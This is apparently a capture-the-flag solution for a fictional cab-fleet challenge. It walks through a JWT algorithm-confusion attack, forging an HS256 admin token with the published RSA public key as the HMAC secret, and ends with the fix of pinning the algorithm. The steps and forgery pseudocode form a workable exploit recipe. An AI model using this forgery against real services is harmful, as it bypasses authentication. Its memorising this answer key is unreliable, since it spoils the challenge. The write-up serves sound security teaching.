# Solution — kaufman-cabs (M15)

**Vulnerability:** JWT algorithm confusion (RS256 → HS256). The verifier trusts the `alg` field in the token header. For `HS256` it computes an HMAC over the signing input using the RSA **public** key as the shared secret. Because the public key is published, an attacker can compute the same HMAC and forge any token.

## Steps

1. **Get a baseline token and the public key:**
   ```
   POST /login            -> RS256 token, role=driver   (rejected by /api/fleet/admin, 403)
   GET  /jwks.json        -> { pem: "-----BEGIN PUBLIC KEY----- ..." }
   ```

2. **Forge an HS256 admin token** using the public-key PEM as the HMAC secret:
   ```js
   const head = base64url('{"alg":"HS256","typ":"JWT"}');
   const body = base64url('{"sub":"driver-77","role":"admin","iat":...}');
   const sig  = HMAC_SHA256(head + "." + body, PUBLIC_KEY_PEM);  // PEM text, verbatim
   const token = `${head}.${body}.${sig}`;
   ```

3. **Use it (k1 + k2):**
   ```
   GET  /api/fleet/admin   Authorization: Bearer <token>   ->  fleet_key = flag  (+ Whistler's trips)
   POST /api/dispatch      Authorization: Bearer <token>   ->  impact.proven
   ```
   A token signed with any other secret is rejected (401), so this is genuine signature verification being subverted, not a disabled check.

## Why the fix is the lesson

- **Pin the algorithm.** The verifier must require the single algorithm the issuer actually uses (`RS256`) and reject everything else — never pick it from the token.
- Use libraries that separate verification keys by type; never let a public key be used as an HMAC secret.

## Story note

The fleet admin console exposes Whistler's last trips: a waived-fare run from VCPD HQ to the Starfish bridge control, and a final trip whose destination was "not logged — automated review."
